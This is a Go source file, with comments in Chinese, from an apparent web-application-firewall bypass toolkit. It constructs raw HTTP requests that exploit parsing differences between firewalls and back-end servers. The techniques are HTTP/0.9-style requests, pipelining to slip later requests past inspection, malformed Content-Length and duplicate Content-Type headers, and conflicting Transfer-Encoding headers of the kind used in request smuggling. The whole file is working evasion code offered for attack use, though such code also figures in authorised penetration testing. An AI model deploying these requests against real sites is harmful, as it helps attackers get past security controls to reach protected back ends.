// protocol_confusion.go 实现基于 HTTP 协议混淆的 WAF 绕过技术。
//
// ProtocolConfusion 通过构造与标准 HTTP 协议略有偏差的请求,利用 WAF 与后端
// 服务器对协议解析差异实现绕过,包括:
//   - HTTP/0.9 风格请求(仅 GET + URL,无 Header)
//   - 流水线请求(多个请求打包发送)
//   - 畸形 Header(Content-Length: -1、双 Content-Type 等)
//   - Transfer-Encoding 操控(chunked/identity 混用、大小写混用)
//
// 所有方法返回字节切片形式的请求文本,调用方应通过原始 socket 发送,
// 而非通过 http.Client(标准 http.Client 会规范化请求)。
package waf_bypass

import (
	"bytes"
	"fmt"
	"net/http"
	"strings"
)

// ProtocolConfusion 是 WAF 绕过用的协议混淆构造器,提供 HTTP/0.9、流水线、
// 畸形 Header、Transfer-Encoding 操控等手法。
//
// 所有方法均不发起网络请求,仅构造请求文本。
type ProtocolConfusion struct{}

// NewProtocolConfusion 创建一个新的 ProtocolConfusion 实例。
func NewProtocolConfusion() *ProtocolConfusion {
	return &ProtocolConfusion{}
}

// HTTP09 构造 HTTP/0.9 风格请求字节: 仅一行 "GET {path}\r\n",无 Host/Header。
// 部分 WAF 仅支持 HTTP/1.x 解析,对 HTTP/0.9 风格的请求会直接放行或解析失败。
// 仅对 GET 请求有意义;非 GET 方法的请求会被强制转为 GET。
func (p *ProtocolConfusion) HTTP09(req *http.Request) []byte {
	if req == nil {
		return nil
	}
	path := req.URL.RequestURI()
	if path == "" {
		path = "/"
	}
	// HTTP/0.9 风格: "GET /path\r\n",无 HTTP 版本与 Header。
	return []byte(fmt.Sprintf("GET %s\r\n", path))
}

// Pipeline 构造流水线请求: 将多个 HTTP/1.1 请求按顺序打包为单个字节流。
// 部分 WAF 仅检查第一个请求,后续请求可绕过 WAF 检查到达后端。
// 每个 Request 会被序列化为标准 HTTP/1.1 请求文本,以 \r\n\r\n 分隔。
func (p *ProtocolConfusion) Pipeline(requests []*http.Request) []byte {
	if len(requests) == 0 {
		return nil
	}
	var buf bytes.Buffer
	for _, req := range requests {
		if req == nil {
			continue
		}
		buf.Write(p.serializeRequest(req))
	}
	return buf.Bytes()
}

// MalformedHeader 构造畸形 Header 请求: 注入非法的 Content-Length(-1)与
// 重复的 Content-Type,利用 WAF 与后端对异常 Header 处理不一致绕过。
// 返回完整 HTTP/1.1 请求文本字节。
func (p *ProtocolConfusion) MalformedHeader(req *http.Request) []byte {
	if req == nil {
		return nil
	}
	path := req.URL.RequestURI()
	if path == "" {
		path = "/"
	}
	host := req.Host
	if host == "" {
		host = req.URL.Host
	}
	var buf bytes.Buffer
	fmt.Fprintf(&buf, "%s %s HTTP/1.1\r\n", req.Method, path)
	fmt.Fprintf(&buf, "Host: %s\r\n", host)
	// 畸形 Content-Length: -1
	buf.WriteString("Content-Length: -1\r\n")
	// 双 Content-Type: application/x-www-form-urlencoded 与 text/plain
	buf.WriteString("Content-Type: application/x-www-form-urlencoded\r\n")
	buf.WriteString("Content-Type: text/plain\r\n")
	// 注入一个含特殊字符的 Header,触发部分 WAF 的解析差异。
	buf.WriteString("X-Shadowless-Fuzz: \r\n")
	// 复制原始请求的关键 Header(除 Content-Length/Content-Type/Host 外)。
	for k, vs := range req.Header {
		lk := strings.ToLower(k)
		if lk == "host" || lk == "content-length" || lk == "content-type" {
			continue
		}
		for _, v := range vs {
			fmt.Fprintf(&buf, "%s: %s\r\n", k, v)
		}
	}
	buf.WriteString("\r\n")
	if req.Body != nil {
		// 附带原始请求体(如果存在)。
		buf.ReadFrom(req.Body)
	}
	return buf.Bytes()
}

// TransferEncodingManipulation 构造 Transfer-Encoding 操控请求:
// 同时注入多个不同大小写/值的 Transfer-Encoding 头,利用 WAF 与后端对
// 多值 Transfer-Encoding 处理不一致绕过。返回完整 HTTP/1.1 请求文本字节。
func (p *ProtocolConfusion) TransferEncodingManipulation(req *http.Request) []byte {
	if req == nil {
		return nil
	}
	path := req.URL.RequestURI()
	if path == "" {
		path = "/"
	}
	host := req.Host
	if host == "" {
		host = req.URL.Host
	}
	var buf bytes.Buffer
	fmt.Fprintf(&buf, "%s %s HTTP/1.1\r\n", req.Method, path)
	fmt.Fprintf(&buf, "Host: %s\r\n", host)
	// 操控 1: 多种大小写混用的 chunked。
	buf.WriteString("Transfer-Encoding: chunked\r\n")
	buf.WriteString("Transfer-Encoding: CHUNKED\r\n")
	// 操控 2: identity 与 chunked 同时存在(部分 WAF 取首,后端取尾)。
	buf.WriteString("Transfer-Encoding: identity, chunked\r\n")
	// 操控 3: 带额外空格的 chunked(部分解析器宽松,部分严格)。
	buf.WriteString("Transfer-Encoding : chunked\r\n")
	// 复制原始请求的关键 Header(除 Host/Transfer-Encoding 外)。
	for k, vs := range req.Header {
		lk := strings.ToLower(k)
		if lk == "host" || lk == "transfer-encoding" || lk == "content-length" {
			continue
		}
		for _, v := range vs {
			fmt.Fprintf(&buf, "%s: %s\r\n", k, v)
		}
	}
	buf.WriteString("\r\n")
	if req.Body != nil {
		buf.ReadFrom(req.Body)
	}
	return buf.Bytes()
}

// serializeRequest 将单个 http.Request 序列化为标准 HTTP/1.1 请求文本字节。
// 仅在 Pipeline 中使用,提供一个标准格式的请求基线。
func (p *ProtocolConfusion) serializeRequest(req *http.Request) []byte {
	path := req.URL.RequestURI()
	if path == "" {
		path = "/"
	}
	host := req.Host
	if host == "" {
		host = req.URL.Host
	}
	var buf bytes.Buffer
	fmt.Fprintf(&buf, "%s %s HTTP/1.1\r\n", req.Method, path)
	fmt.Fprintf(&buf, "Host: %s\r\n", host)
	for k, vs := range req.Header {
		lk := strings.ToLower(k)
		if lk == "host" {
			continue
		}
		for _, v := range vs {
			fmt.Fprintf(&buf, "%s: %s\r\n", k, v)
		}
	}
	if req.Body != nil {
		bodyBytes := readBodyForSerialize(req)
		if len(bodyBytes) > 0 {
			fmt.Fprintf(&buf, "Content-Length: %d\r\n", len(bodyBytes))
			buf.WriteString("\r\n")
			buf.Write(bodyBytes)
		} else {
			buf.WriteString("\r\n")
		}
	} else {
		buf.WriteString("\r\n")
	}
	return buf.Bytes()
}

// readBodyForSerialize 读取请求体用于序列化,不修改原请求的 Body。
// 由于 http.Request.Body 是 io.ReadCloser,读取后会消耗;此处通过 Clone
// 已在调用方完成,因此直接读取即可。
func readBodyForSerialize(req *http.Request) []byte {
	if req.Body == nil {
		return nil
	}
	buf := make([]byte, 0, 1024)
	tmp := make([]byte, 1024)
	for {
		n, err := req.Body.Read(tmp)
		if n > 0 {
			buf = append(buf, tmp[:n]...)
		}
		if err != nil {
			break
		}
	}
	return buf
}
